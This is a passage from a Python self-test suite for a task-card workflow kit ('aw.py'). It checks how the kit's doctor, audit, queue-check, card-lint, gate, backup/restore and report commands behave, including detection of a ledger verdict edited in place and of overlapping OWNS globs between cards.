    (G / "AGENTS.md.off").rename(G / "AGENTS.md")
    check("doctor: fresh install prints OK for kit-files and kit-v2 and WARN for a .gitignore without .env; "
          "a covering .gitignore -> OK; a missing AGENTS.md -> WARN kit-v2 naming it",
          "DOCTOR OK kit-files: all present" in out and "DOCTOR OK kit-v2: all present" in out and "DOCTOR WARN gitignore: missing: .env" in out
          and "DOCTOR OK gitignore: covers" in out2 and "DOCTOR WARN kit-v2: missing: AGENTS.md" in out2, out + out2)
    if shutil.which("git"):
        sh(["git", "init", "-q"], cwd=G)
        sh(["git", "config", "user.name", "Self Test"], cwd=G)
        sh(["git", "config", "user.email", "selftest@example.invalid"], cwd=G)
        rc, out = aw(G, "doctor")
        check("doctor: a repository with user.name and user.email -> OK git-identity", "DOCTOR OK git-identity:" in out, out)
    else:
        skip("doctor: a repository with user.name and user.email -> OK git-identity", "no git on PATH")
    # S-61 (AUD-84): doctor names the quote break (WARN only) and prints OK when bash -c keeps its quotes
    rc, out = aw(G, "doctor", env={**os.environ, "MSYS": "noglob"})
    check("doctor: MSYS=noglob in the environment -> WARN transport naming MSYS=noglob and AUD-81", "DOCTOR WARN transport: MSYS=noglob" in out and "AUD-81" in out, out)
    rc, out = aw(G, "doctor", env={k: v for k, v in os.environ.items() if k != "MSYS"})
    if "DOCTOR OK bash:" in out:
        check("doctor: without MSYS and with a bash that keeps double quotes -> OK transport", "DOCTOR OK transport:" in out, out)
    else:
        skip("doctor: without MSYS and with a bash that keeps double quotes -> OK transport", "no bash found by doctor")

    # ---- audit: stale WORKLOG, the card's closed OWNS list, a ledger row edited in place
    A = new_project(work, "gapaudit")
    ap = A / ".hermes/plans"
    aw(A, "gate", "baseline")
    aw(A, "ratchet", "--raise", "3", "--i-am-architect")
    put(A, ".hermes/plans/cards/T-050.md", LINT_CARD_ROTE)
    aw(A, "integrity", "--write-baseline", "--i-am-architect")
    t = time.time()
    for f in (ap / "gate_output").glob("*.txt"):
        os.utime(f, (t - 10000, t - 10000))
    os.utime(ap / "WORKLOG.md", (t - 7200, t - 7200))
    rc, out = aw(A, "audit")
    os.utime(ap / "gate_output/baseline.txt", (t, t))
    rc2, out2 = aw(A, "audit")
    check("audit: a WORKLOG two hours older than a card's gate file -> WARN; the audit's own audit-*.txt never triggers it",
          "WARN WORKLOG older" not in out and "WARN WORKLOG older than newest gate_output" in out2, out + out2)
    aw(A, "start", "T-050")
    put(A, "src/a.py", "x = 1\n")
    rc, out = aw(A, "audit", "T-050", env={"OWNS": "src/a.py,src/b.py"})
    check("RED: audit with an OWNS env wider than the card's closed list -> OWNS-DECLARED, AUDIT FAIL",
          rc == 1 and "OWNS-DECLARED differs from the card: missing_from_env=[] not_in_card=['src/b.py']" in out
          and out.strip().splitlines()[-1].startswith("AUDIT FAIL"), out)
    aw(A, "start", "T-050")
    rc, out = aw(A, "audit", "T-050", env={"OWNS": "src/a.py"})
    led = ap / "AUDIT_LEDGER.md"
    b = led.read_bytes()
    led.write_bytes(b.replace(b"verdict=FAIL", b"verdict=PASS", 1))
    aw(A, "start", "T-050")
    rc2, out2 = aw(A, "audit", "T-050", env={"OWNS": "src/a.py"})
    check("RED: one ledger verdict edited in place (same length, nothing cut) -> LEDGER-REWRITTEN, AUDIT FAIL; the audit before the edit passed",
          rc == 0 and out.strip().splitlines()[-1].startswith("AUDIT PASS") and b.count(b"verdict=FAIL") == 1
          and rc2 == 1 and "LEDGER LEDGER-REWRITTEN" in out2 and led.read_bytes().count(b"### RE-AUDIT") == b.count(b"### RE-AUDIT"), out + out2)

    # ---- queue-check: OWNS overlap between cards (literal vs glob, glob vs glob, Depends)
    def card(cid, owns, dep="-"):
        return LINT_CARD_ROTE.replace("T-050", cid).replace("src/a.py", owns).replace("Depends: -", "Depends: " + dep)
    put(A, ".hermes/plans/cards/T-051.md", card("T-051", "src/a*x.py"))
    put(A, ".hermes/plans/cards/T-052.md", card("T-052", "src/k*z.py"))
    put(A, ".hermes/plans/cards/T-053.md", card("T-053", "src/kb*.py"))
    done = "QUEUE DONE 0 PASS / 0 FAIL / 0 STOP\n"
    put(A, ".hermes/plans/cards/QUEUE_gap1.md", "# QUEUE\nChain: base=3 | T-050:+0 T-051:+0 T-052:+0 | final=3\n" + done)
    put(A, ".hermes/plans/cards/QUEUE_gap2.md", "# QUEUE\nChain: base=3 | T-052:+0 T-053:+0 | final=3\n" + done)
    rc1, o1 = aw(A, "queue-check", ".hermes/plans/cards/QUEUE_gap1.md")
    rc2, o2 = aw(A, "queue-check", ".hermes/plans/cards/QUEUE_gap2.md")
    put(A, ".hermes/plans/cards/T-053.md", card("T-053", "src/kb*.py", "T-052"))
    rc3, o3 = aw(A, "queue-check", ".hermes/plans/cards/QUEUE_gap2.md")
    check("queue-check: three cards with no common file (a literal next to a glob that only shares its prefix) -> OK",
          rc1 == 0 and "QUEUE-CHECK OK chain=3 -> ... -> 3" in o1, o1)
    check("RED: queue-check: two globs that can match one file (`src/k*z.py`, `src/kb*.py`) without Depends -> FAIL; with Depends -> OK",
          rc2 == 1 and "T-053: OWNS 'src/kb*.py' overlaps earlier T-052" in o2 and rc3 == 0 and "QUEUE-CHECK OK" in o3, o2 + o3)

    # ---- card-lint: rules whose condition could flip unnoticed
    LG = new_project(work, "gaplint")
    aw(LG, "ratchet", "--raise", "3", "--i-am-architect")

    def lint(text, *flags):
        put(LG, ".hermes/plans/cards/T-050.md", pin61(text))
        return aw(LG, "card-lint", "T-050", *flags)
    R = LINT_CARD_ROTE
    noproof = R.replace("$ bash tools/gate.sh pre-T-050\nGATE OK count=3 min=3\n", "$ bash tools/gate.sh pre-T-050\nGATE OK\n")
    assert noproof != R
    for name, text, flags, want_rc, must, must_not in (
        ("L40: the last GATE row does not expect AUDIT PASS", R.replace("re_audit.sh T-050` | `AUDIT PASS` |", "re_audit.sh T-050` | `ok 1` |"), (), 1,
         "LINT ERROR L40 line 43: the LAST GATE row must be", None),
        ("L17: STEPS rows numbered 1, 3", R.replace("| 2 | `timeout --signal=KILL 30 bash -o pipefail -c", "| 3 | `timeout --signal=KILL 30 bash -o pipefail -c"), (), 1, "table row # '3' should be 2", None),
        ("L19: CHAIN says MEASURED, the DRY-RUN PROOF shows no count", noproof, (), 1, "LINT ERROR L19", None),
        ("L19 stays silent when the same card says UNMEASURED", noproof.replace("(MEASURED)", "(UNMEASURED)"), (), None, "CARD-LINT", " L19 "),
        ("L02: a two-letter title", R.replace("# T-050 - probe", "# T-050 - ab"), (), 1, "LINT ERROR L02 line 1: title too short", None),
        ("L02 accepts a three-letter title", R.replace("# T-050 - probe", "# T-050 - abc"), (), 0, "CARD-LINT OK errors=0", "L02"),
        ("L04: a T- card in the CENSUS lane", R.replace("Lane: ROTE", "Lane: CENSUS"), (), 1, "a T- card must use Lane: ROTE (got CENSUS)", None),
        ("L01: a BOM", b"\xef\xbb\xbf" + R.encode("utf-8"), (), 1, "LINT ERROR L01 line 1: BOM at byte 0", None),
        ("L16: AFTER raises the floor to another number (WARN; --strict fails on it)",
         R.replace("Architect: re-baseline? no.", "Architect: ratchet --raise 9 after this card."), ("--strict",), 1, "LINT WARN L16 line 58: AFTER raises the floor", None),
        ("L40: no OWNS= on the re_audit row (WARN)", R.replace("env OWNS='src/a.py' bash tools/re_audit.sh", "bash tools/re_audit.sh"), (), 0,
         "LINT WARN L40 line 43: no OWNS='...' on the re_audit row", None),
    ):
        rc, out = lint(text, *flags)
        check("card-lint " + name, (want_rc is None or rc == want_rc) and must in out and (must_not is None or must_not not in out) and "Traceback" not in out, out)


def section_gaps2(work: Path):
    """Engine behaviour that survived a one-token mutation after 2.8.2 (second series): each check fails on a named mutant."""
    print("\n-- gaps, second series: engine commands")
    G = new_project(work, "gaps2")
    plans = G / ".hermes/plans"

    def put(P, rel, data):
        (P / rel).parent.mkdir(parents=True, exist_ok=True)
        (P / rel).write_bytes(data if isinstance(data, bytes) else data.encode("utf-8"))

    # ---- C1-01 the gate parses the count the suite printed on STDOUT (kills H31, aw.py:189)
    put(G, "tests/out_only.py", 'print("Ran 3 tests")\n')
    env0 = (G / "tools/kit.env").read_text(encoding="utf-8")
    put(G, "tools/kit.env", "\n".join((f"TEST_CMD={sys.executable} -I -B tests/out_only.py" if ln.startswith("TEST_CMD=") else ln)
                                     for ln in env0.split("\n")))
    rc, out = aw(G, "gate", "stdout")
    put(G, "tools/kit.env", env0)
    check("gate reads the count from the suite's STDOUT (a mutant that keeps only stderr -> count=0 -> GATE FAIL)",
          rc == 0 and "GATE OK count=3 min=0" in out, (rc, out))

    # ---- C1-02 an invalid COUNT_REGEX in kit.env is a named refusal, not a Traceback (kills T27, H60; aw.py:71-72)
    put(G, "tools/kit.env", "\n".join(("COUNT_REGEX=(" if ln.startswith("COUNT_REGEX=") else ln) for ln in env0.split("\n")))
    rc, out = aw(G, "gate", "badrx")
    put(G, "tools/kit.env", env0)
    check("RED: an invalid COUNT_REGEX in kit.env -> exit 2 naming COUNT_REGEX, no Traceback, no gate file",
          rc == 2 and "COUNT_REGEX is not a valid regex" in out and "Traceback" not in out
          and not (plans / "gate_output/badrx.txt").exists(), (rc, out))

    # ---- C1-03 a missing kit.env is a named refusal (kills H16, aw.py:64)
    (G / "tools/kit.env").rename(G / "tools/kit.env.off")
    rc, out = aw(G, "gate", "noenv")
    (G / "tools/kit.env.off").rename(G / "tools/kit.env")
    check("RED: a missing tools/kit.env -> exit 2 naming the file, no Traceback",
          rc == 2 and "tools/kit.env missing" in out and "Traceback" not in out, (rc, out))

    # ---- C1-04 six refusals keep their exit code and their word (kills T119, H61, H53, H35, H49, T43)
    ra, oa = aw(G, "integrity", "--write-baseline")
    rb, ob = aw(G, "audit", "T-001", "T-002")
    rh, oh = aw(G, "gate", "--help")
    rq, oq = aw(G, "queue-check", "nope.md")
    put(G, "e_old.txt", "")
    put(G, "e_new.txt", "x\n")
    put(G, "src/p.txt", "a\n")
    rp, op = aw(G, "patch", "src/p.txt", "e_old.txt", "e_new.txt")
    rc_l, oc_l = aw(G, "card-lint", "T-999")
    check("six refusals keep their exit code and their word: integrity --write-baseline -> 2 architect-only; audit with two ids -> 2 usage; "
          "gate --help -> 0 usage; a missing queue file -> 1 not found, no Traceback; an empty patch OLD -> 1 REFUSED with the file untouched; "
          "card-lint on a missing card -> 2 CARD-LINT ERROR naming plans/cards/T-999.md",
          ra == 2 and "--write-baseline is architect-only" in oa
          and rb == 2 and "usage: aw.py audit" in ob
          and rh == 0 and "usage: aw.py" in oh
          and rq == 1 and "queue-check: nope.md not found" in oq and "Traceback" not in oq
          and rp == 1 and "PATCH REFUSED: OLD is empty" in op and (G / "src/p.txt").read_bytes() == b"a\n"
          and rc_l == 2 and "CARD-LINT ERROR card not found:" in oc_l and "plans/cards/T-999.md" in oc_l.replace(os.sep, "/"),
          (ra, oa, rb, ob, rh, oh, rq, oq, rp, op, rc_l, oc_l))

    # ---- C1-05 RED: backup refuses a file outside the project and a missing file (kills H115, aw.py:487)
    outside = work / "outside_gaps2.txt"
    put(work, "outside_gaps2.txt", "x\n")
    r1, o1 = aw(G, "backup", "T-070", str(outside))
    r2, o2 = aw(G, "backup", "T-070", "src/missing.py")
    check("RED: backup refuses a file outside the project and a missing file: exit 1, one message for both, no Traceback, no backups/T-070",
          r1 == 1 and "backup: not a file inside the project" in o1 and "Traceback" not in o1
          and r2 == 1 and "backup: not a file inside the project" in o2 and "Traceback" not in o2
          and not (plans / "backups/T-070").exists(), (r1, o1, r2, o2))

    # ---- C1-06 restore re-creates the directory a backed-up file lived in (kills H25, aw.py:518)
    put(G, "deep/dir/x.py", "v1\n")
    aw(G, "start", "T-071")
    aw(G, "backup", "T-071", "deep/dir/x.py")
    shutil.rmtree(G / "deep")
    rc, out = aw(G, "restore", "T-071")
    check("restore re-creates a removed directory: RESTORED 1, the file back with its bytes, no Traceback",
          rc == 0 and (G / "deep/dir/x.py").read_bytes() == b"v1\n" and "Traceback" not in out, (rc, out))

    # ---- C1-07 report: the newest QUEUE file, its Chain: line and the last five re-audits (kills H102, H91, H40, H6)
    R = new_project(work, "gaps2rep")
    rp = R / ".hermes/plans"
    aw(R, "report")
    rep0 = (rp / "REPORT_latest.md").read_text(encoding="utf-8")
    put(R, ".hermes/plans/cards/QUEUE_a.md", "# QUEUE\nChain: base=3 | T-050:+0 T-051:+0 | final=3\n")
    put(R, ".hermes/plans/cards/QUEUE_b.md", "# QUEUE\nno chain here\n")
    t = time.time()
    os.utime(rp / "cards/QUEUE_b.md", (t - 900, t - 900))
    os.utime(rp / "cards/QUEUE_a.md", (t, t))
    with (rp / "WORKLOG.md").open("a", encoding="utf-8", newline="\n") as f:
        f.write("## T-050 | 2026-01-01T00:00:00 | PASS | gate=OK count=3\n")
    with (rp / "AUDIT_LEDGER.md").open("a", encoding="utf-8", newline="\n") as f:
        f.write("".join(f"### RE-AUDIT n{i}\n" for i in range(1, 7)))
    aw(R, "report")
    rep1 = (rp / "REPORT_latest.md").read_text(encoding="utf-8")
    os.utime(rp / "cards/QUEUE_b.md", (t + 5, t + 5))
    aw(R, "report")
    rep2 = (rp / "REPORT_latest.md").read_text(encoding="utf-8")
    check("report: no QUEUE file -> none; the newest QUEUE -> 'QUEUE_a.md 1/2 in WORKLOG, not done: T-051'; only the last five re-audits; "
          "a queue without a Chain: line -> '(no Chain: line)'",
          "queue: none (no .hermes/plans/cards/QUEUE*.md)" in rep0 and "## last re-audits\n(none)\n" in rep0
          and "queue: QUEUE_a.md 1/2 in WORKLOG, not done: T-051" in rep1
          and "### RE-AUDIT n1\n" not in rep1 and all(f"### RE-AUDIT n{i}\n" in rep1 for i in range(2, 7))
          and "queue: QUEUE_b.md (no Chain: line)" in rep2, (rep0, rep1, rep2))

    # ---- C1-08 doctor: the counts of its last line, ledger-s8, one FAIL (kills H22, H103, H109)
    D = new_project(work, "gaps2doc")
    dp = D / ".hermes/plans"

    def counts(o):
        """(WARN lines, FAIL lines, last line): the summary line is last and itself starts with 'DOCTOR FAIL' on a failing run."""
        ls = o.strip().splitlines()
        return (sum(1 for x in ls[:-1] if x.startswith("DOCTOR WARN ")),
                sum(1 for x in ls[:-1] if x.startswith("DOCTOR FAIL ")), ls[-1])

    rc1, out1 = aw(D, "doctor")
    w1, f1, last1 = counts(out1)
    led = dp / "AUDIT_LEDGER.md"
    b = led.read_bytes()
    put(D, ".hermes/plans/AUDIT_LEDGER.md", b + b"\n## 9. EXTRA\n")
    rc2, out2 = aw(D, "doctor")
    led.write_bytes(b)
    (D / "tools/re_audit.sh").rename(D / "tools/re_audit.sh.off")
    rc3, out3 = aw(D, "doctor")
    aw(D, "report")
    rep = (dp / "REPORT_latest.md").read_text(encoding="utf-8")
    (D / "tools/re_audit.sh.off").rename(D / "tools/re_audit.sh")
    w3, f3, last3 = counts(out3)
    check("doctor: the last line counts its own WARN and FAIL lines; ledger-s8 OK, then WARN after a '## 9.' heading; "
          "a missing tools/re_audit.sh -> exit 1, one FAIL line, and the report repeats warn/fail",
          last1 == f"DOCTOR PASS warn={w1} fail=0" and w1 >= 1 and "DOCTOR OK ledger-s8:" in out1
          and "DOCTOR WARN ledger-s8:" in out2
          and rc3 == 1 and "DOCTOR FAIL kit-files: missing: tools/re_audit.sh" in out3 and f3 == 1
          and last3 == f"DOCTOR FAIL warn={w3} fail=1"
          and f"doctor: FAIL warn={w3} fail=1 (full: `aw.py doctor`)" in rep, (last1, out1, out2, last3, rep[-300:]))

    # ---- C1-09 modules: one existing file under two same-wave globs (kills H71, aw.py:1109)
    M = new_project(work, "gaps2mod")
    head = "# MODULES\n| ID | Module | Purpose | OWNS | Depends | Wave | Gate | Decides | Status |\n|---|---|---|---|---|---|---|---|---|\n"
    put(M, ".hermes/plans/MODULES.md", head + "| M-01 | core | the core | src/*.py | - | W-1 | gate | architect | TODO |\n"
        "| M-02 | api | the api | src/a* | - | W-1 | gate | architect | TODO |\n")
    put(M, "src/a.py", "x\n")
    rc1, o1 = aw(M, "modules")
    put(M, ".hermes/plans/MODULES.md", head + "| M-01 | core | the core | src/*.py | - | W-1 | gate | architect | TODO |\n"
        "| M-02 | api | the api | lib/*.py | - | W-1 | gate | architect | TODO |\n")
    put(M, "lib/b.py", "x\n")
    rc2, o2 = aw(M, "modules")
    check("modules: two same-wave globs that both match one existing file -> exit 1 'both own an existing file via'; "
          "the same two globs disjoint -> MODULES OK modules=2 waves=1",
          rc1 == 1 and "both own an existing file via" in o1 and rc2 == 0 and "MODULES OK modules=2 waves=1" in o2, (rc1, o1, rc2, o2))

    # ---- C1-10 improve: exact counts and a four-column status update (kills H69, T60, aw.py:653-656)
    I = new_project(work, "gaps2imp")
    with (I / ".hermes/plans/ARCHITECT_FEEDBACK.md").open("a", encoding="utf-8", newline="\n") as f:
        f.write("## 2026-01-01 | F-001 | skips red | OPEN\n## 2026-01-02 | F-002 | wrong count | IGNORED\n"
                "## 2026-01-03 | F-003 | slow gate | APPLIED\n## 2026-01-04 | status F-001 | re-checked | APPLIED\n")
    rc, out = aw(I, "improve")
    check("improve: four-column rows count once each and a later 'status F-001' row moves that entry (OPEN=0 APPLIED=2 IGNORED=1); "
          "only the IGNORED entry gets an action",
          "IMPROVE feedback OPEN=0 APPLIED=2 IGNORED=1 AUTOMATED=0" in out
          and "IMPROVE ACTION ignored-correction F-002 (wrong count)" in out and "open-correction" not in out, out)

    # ---- C1-11 next-id skips non-.md files, templates and the guide (kills H67, T57, aw.py:581)
    N = new_project(work, "gaps2ids")

    def nid():
        return aw(N, "next-id", "T")[1].strip().splitlines()[-1]

    base = nid()
    put(N, ".hermes/plans/cards/T-700.md", "# T-700 - probe\n")
    n1 = nid()
    (N / ".hermes/plans/cards/T-700.md").rename(N / ".hermes/plans/cards/T-700.md.off")
    n2 = nid()
    put(N, ".hermes/plans/cards/X.template.md", "# T-800 - example\n")
    n3 = nid()
    with (N / ".hermes/plans/GUIDE.md").open("a", encoding="utf-8", newline="\n") as f:
        f.write("\n# T-900 - example\n")
    n4 = nid()
    check("next-id: a card title counts (T-701), while a renamed .off file, a *.template.md and a '# T-900' line in GUIDE.md count for nothing",
          n1 == "T-701" and n2 == base and n3 == base and n4 == base, (base, n1, n2, n3, n4))

    # ---- C1-12 audit without WORKLOG.md (kills H28, aw.py:456)
    A = new_project(work, "gaps2aud")
    ap = A / ".hermes/plans"
    aw(A, "gate", "baseline")
    (ap / "WORKLOG.md").rename(ap / "WORKLOG.md.off")
    rc, out = aw(A, "audit")
    (ap / "WORKLOG.md.off").rename(ap / "WORKLOG.md")
    check("audit without WORKLOG.md: no Traceback and the last line is still a verdict",
          "Traceback" not in out and out.strip().splitlines()[-1].startswith("AUDIT "), (rc, out))

    # ---- C1-13 RED: a legacy task-start marker still reports a file outside OWNS (kills T19, T110, aw.py:375/383)
    aw(A, "ratchet", "--raise", "3", "--i-am-architect")
    put(A, ".hermes/plans/cards/T-050.md", LINT_CARD_ROTE)
    aw(A, "integrity", "--write-baseline", "--i-am-architect")
    aw(A, "start", "T-050")
    rec = json.loads((A / ".aw/task-start").read_text(encoding="utf-8"))
    rec.update(version=1, files={}, t0=time.time())
    put(A, ".aw/task-start", json.dumps(rec))
    time.sleep(0.05)
    put(A, "src/a.py", "x = 1\n")
    put(A, "src/zz_out.py", "x\n")
    rc, out = aw(A, "audit", "T-050", env={"OWNS": "src/a.py"})
    check("RED: a legacy v1 task-start marker still reports the file outside OWNS: exit 1, 'OWNS 1 outside OWNS', 'OUT src/zz_out.py'",
          rc == 1 and "OWNS 1 outside OWNS" in out and "OUT src/zz_out.py" in out, (rc, out))


def section_gaps3(work: Path):
    """OWNS overlap and card parsing that survived a one-token mutation after 2.8.2 (second series)."""
    print("\n-- gaps, second series: queue-check overlap and card-lint")

    def put(P, rel, data):
        (P / rel).parent.mkdir(parents=True, exist_ok=True)
        (P / rel).write_bytes(data if isinstance(data, bytes) else data.encode("utf-8"))

    # ---- queue-check: _overlap, in both card orders
    Q = new_project(work, "gaps3q")
    aw(Q, "gate", "baseline")
    aw(Q, "ratchet", "--raise", "3", "--i-am-architect")
    aw(Q, "integrity", "--write-baseline", "--i-am-architect")
    for cid, owns in (("T-061", "src/a*.py"), ("T-062", "src/k*.py"), ("T-063", "src/k*x.py"), ("T-064", "src/kb*.py"), ("T-065", "src/k*a*z.py")):
        put(Q, f".hermes/plans/cards/{cid}.md", LINT_CARD_ROTE.replace("T-050", cid).replace("src/a.py", owns))

    def queue(name, a, b):
        put(Q, f".hermes/plans/cards/{name}.md", f"# QUEUE\nChain: base=3 | {a}:+0 {b}:+0 | final=3\nQUEUE DONE 0 PASS / 0 FAIL / 0 STOP\n")
        return aw(Q, "queue-check", f".hermes/plans/cards/{name}.md")
    rc, out = queue("QUEUE_g1", "T-061", "T-062")
    check("queue-check: two globs with different literal prefixes and the same tail (`src/a*.py`, `src/k*.py`) share no file -> OK",
          rc == 0 and "QUEUE-CHECK OK" in out, out)
    rc1, o1 = queue("QUEUE_g2", "T-063", "T-064")
    rc2, o2 = queue("QUEUE_g3", "T-064", "T-063")
    check("RED: queue-check: `src/k*x.py` and `src/kb*.py` can match one file -> FAIL in either card order",
          rc1 == 1 and "T-064: OWNS 'src/kb*.py' overlaps earlier T-063" in o1 and rc2 == 1 and "T-063: OWNS 'src/k*x.py' overlaps earlier T-064" in o2, o1 + o2)
    rc1, o1 = queue("QUEUE_g4", "T-065", "T-064")
    rc2, o2 = queue("QUEUE_g5", "T-064", "T-065")
    check("RED: queue-check: a glob with two wildcards (`src/k*a*z.py`) against `src/kb*.py` -> FAIL in either card order",
          rc1 == 1 and "T-064: OWNS 'src/kb*.py' overlaps earlier T-065" in o1 and rc2 == 1 and "T-065: OWNS 'src/k*a*z.py' overlaps earlier T-064" in o2, o1 + o2)
    # S-155 (P-39): queue-check runs integrity on the green path
    QI = new_project(work, "s155qi"); aw(QI, "gate", "baseline"); aw(QI, "ratchet", "--raise", "3", "--i-am-architect")
    put(QI, ".hermes/plans/cards/T-061.md", LINT_CARD_ROTE.replace("T-050", "T-061")); put(QI, ".aw/checks.d/demo.py", "print('ZERO demo', 0)\n")
    aw(QI, "integrity", "--write-baseline", "--i-am-architect"); put(QI, ".hermes/plans/cards/QUEUE_i1.md", "# QUEUE\nChain: base=3 | T-061:+0 | final=3\n")
    rc1, o1 = aw(QI, "queue-check", ".hermes/plans/cards/QUEUE_i1.md")
    check("queue-check (S-155): green queue and a green judge (`ZERO demo 0`) -> exit 0 and the last line `QUEUE-CHECK integrity: INTEGRITY OK`", rc1 == 0 and o1.strip().splitlines()[-1].startswith("QUEUE-CHECK integrity: INTEGRITY OK"), o1)
    put(QI, ".hermes/plans/WORKLOG.md", "## T-061 | 2026-12-12T10:00:00+02:00 | FAIL | x\n"); rcf, of = aw(QI, "queue-check", ".hermes/plans/cards/QUEUE_i1.md")
    check("RED: queue-check (S-157, P-40): a Chain id with a WORKLOG `FAIL` entry -> exit 1, the line names `T-061` and `F-44`, and no `QUEUE-CHECK OK` line", rcf == 1 and "T-061: WORKLOG already has a FAIL/STOP entry" in of and "F-44" in of and "QUEUE-CHECK OK" not in of, of)
    put(QI, ".hermes/plans/WORKLOG.md", "## T-061 | 2026-12-12T10:00:00+02:00 | PASS | x\n"); rcp, op = aw(QI, "queue-check", ".hermes/plans/cards/QUEUE_i1.md")
    check("queue-check (S-157, P-40): the same id with a WORKLOG `PASS` entry -> exit 0 and no `F-44` line", rcp == 0 and "F-44" not in op, op)
    put(QI, ".aw/checks.d/demo.py", "print('ZERO demo', 1)\n"); rc2, o2 = aw(QI, "queue-check", ".hermes/plans/cards/QUEUE_i1.md")
    check("RED: queue-check (S-155): the same queue with the judge printing `ZERO demo 1` -> exit != 0 and `QUEUE-CHECK FAIL integrity: INTEGRITY FAIL` naming demo", rc2 != 0 and "QUEUE-CHECK FAIL integrity: INTEGRITY FAIL" in o2 and "demo" in o2 and "QUEUE-CHECK OK" not in o2, o2)  # S-157: AUD-159

    # S-200 (AUD-191): Depends satisfied by the LAST WORKLOG heading's STATUS (3rd field) of ANY id, not only Chain ids
    QD = new_project(work, "s200qd"); aw(QD, "gate", "baseline"); aw(QD, "ratchet", "--raise", "3", "--i-am-architect")
    for cid, dep in (("T-061", "SPEC-900"), ("T-062", "T-901"), ("T-063", "T-902"), ("T-064", "T-903")):
        put(QD, f".hermes/plans/cards/{cid}.md", LINT_CARD_ROTE.replace("T-050", cid).replace("Depends: -", "Depends: " + dep))
    aw(QD, "integrity", "--write-baseline", "--i-am-architect")
    put(QD, ".hermes/plans/WORKLOG.md", "## SPEC-900 | 2026-12-12T10:00:00+02:00 | PASS | x\n## T-902 | 2026-12-12T10:00:00+02:00 | FAIL | x\n## T-903 | 2026-12-12T10:00:00+02:00 | FAIL | text with PASS inside\n")

    def qd(cid):
        put(QD, f".hermes/plans/cards/QUEUE_d{cid}.md", f"# QUEUE\nChain: base=3 | {cid}:+0 | final=3\n")
        return aw(QD, "queue-check", f".hermes/plans/cards/QUEUE_d{cid}.md")
    ra, oa = qd("T-061"); rb, ob = qd("T-062"); rc_, oc = qd("T-063"); rd, od = qd("T-064")
    check("queue-check (S-200): Depends SPEC-900 (not in the Chain) with WORKLOG `## SPEC-900 | <ts> | PASS` -> no Depends error", "Depends SPEC-900" not in oa, oa)
    check("RED: queue-check (S-200): Depends T-901 with no WORKLOG heading -> the `Depends T-901 is not earlier` error", rb == 1 and "T-062: Depends T-901 is not earlier in the Chain and has no PASS in WORKLOG" in ob, ob)
    check("RED: queue-check (S-200): Depends T-902 whose last heading is FAIL -> the Depends error", rc_ == 1 and "T-063: Depends T-902 is not earlier" in oc, oc)
    put(QD, ".hermes/plans/WORKLOG.md", "## T-903 | 2026-12-12T10:00:00+02:00 | PASS | text with FAIL inside\n"); rd, od = qd("T-064")
    check("queue-check (S-200): heading `## T-903 | <ts> | PASS | text with FAIL inside` -> done, no Depends error", "Depends T-903" not in od, od)
    put(QD, ".hermes/plans/WORKLOG.md", "## T-903 | 2026-12-12T10:00:00+02:00 | PASS | x\n## T-903 | 2026-12-12T11:00:00+02:00 | FAIL | x\n"); rd, od = qd("T-064")
    check("RED: queue-check (S-200): PASS then FAIL for one id -> the last heading wins, Depends error", "T-064: Depends T-903 is not earlier" in od, od)

    # ---- card-lint: fence borders, exempt sections, which lines are commands, the line a finding names
    LG = new_project(work, "gaps3lint")
    aw(LG, "ratchet", "--raise", "3", "--i-am-architect")

    def lint(text):
        put(LG, ".hermes/plans/cards/T-050.md", pin61(text))
        return aw(LG, "card-lint", "T-050")
    R = LINT_CARD_ROTE
    P2 = "python3 -I -B tools/aw.py patch src/a.py old.txt"
    OK = "CARD-LINT OK errors=0"
    rows = (
        ("L14: CHAIN arithmetic is reported at the CHAIN line itself",
         "CHAIN: ran=3 +0 -> ran=3 (MEASURED)", "CHAIN: ran=3 +1 -> ran=3 (MEASURED)", 1, "LINT ERROR L14 line 39: CHAIN arithmetic: 3+1 != 3", None),
        ("L06: a placeholder on the line after an EMPTY fenced block is outside the fence",
         "## OWNS\n", "```text\n```\nTODO fill this\n\n## OWNS\n", 1, "LINT ERROR L06 line 9: placeholder 'TODO' left in", None),
        ("a placeholder inside the SECOND of two adjacent fenced blocks stays inside a fence",
         "## OWNS\n", "```text\nfirst\n```\n```text\nTODO inside a block\n```\n\n## OWNS\n", 0, OK, " L06 "),
        ("a `## GATE` line inside a heredoc body is not a section heading",
         "x = 1\nEOF\n", "x = 1\n## GATE\nEOF\n", 0, OK, None),
        ("L06 skips prose inside DRY-RUN PROOF",
         "## DRY-RUN PROOF\n", "## DRY-RUN PROOF\nTODO was printed by the tool and is kept verbatim\n", 0, OK, " L06 "),
        ("L16 skips a fenced line outside DRY-RUN PROOF",
         "x = 1\nEOF\n", "x = 1  # min=9\nEOF\n", 0, OK, " L16 "),
        ("L12: a two-argument `aw.py patch` in a STEPS shell block is a command",
         "cat > src/a.py <<'EOF'\n", P2 + "\ncat > src/a.py <<'EOF'\n", 1, "LINT ERROR L12 line 30: aw.py patch needs exactly 3 args", None),
        ("the same line as a comment in that shell block is not a command",
         "cat > src/a.py <<'EOF'\n", "# " + P2 + "\ncat > src/a.py <<'EOF'\n", 0, OK, " L12 "),
        ("the same command quoted in a ```text block of BACKUP is not a command",
         "NEW: src/a.py\n", "NEW: src/a.py\n\n```text\nexample only: `" + P2 + "`\n```\n", 0, OK, " L12 "),
        ("the same command in a shell block of GOAL (not a command section) is not a command",
         "## OWNS\n", "```bash\n" + P2 + "\n```\n\n## OWNS\n", 0, OK, " L12 "),
        ("L15 names the PRE-FLIGHT count, not the floor",
         "| `GATE OK count=3 min=3` |\n| 2 | `timeout --signal=KILL 120 python3 -I -B tools/aw.py integrity`", "| `GATE OK count=4 min=3` |\n| 2 | `timeout --signal=KILL 120 python3 -I -B tools/aw.py integrity`",
         1, "PRE-FLIGHT count=4 != CHAIN ran=3", None),
    )
    for name, old, new, want_rc, must, must_not in rows:
        assert R.count(old) == 1, old
        rc, out = lint(R.replace(old, new))
        check("card-lint " + name, rc == want_rc and must in out and (must_not is None or must_not not in out) and "Traceback" not in out, out)


def section_gaps_mod1(work: Path):
    """Behaviour that a one-token change of effort.py, init_project.py or setup_project.py could alter with the suite still green.
    Replays the survivors of wk/D1_effort.jsonl (29), wk/D1_init.jsonl (25) and wk/D1_setup.jsonl (19); every check names the rows it kills."""
    print("\n-- gaps, third series: effort.py, init_project.py, setup_project.py")
    py = sys.executable
    INIT = str(KIT / "init_project.py")
    SETUP = str(KIT / "setup_project.py")

    def put(P, rel, data):
        (P / rel).parent.mkdir(parents=True, exist_ok=True)
        (P / rel).write_bytes(data if isinstance(data, bytes) else data.encode("utf-8"))

    def ini(*a):
        return sh([py, "-B", INIT, *a], cwd=work)

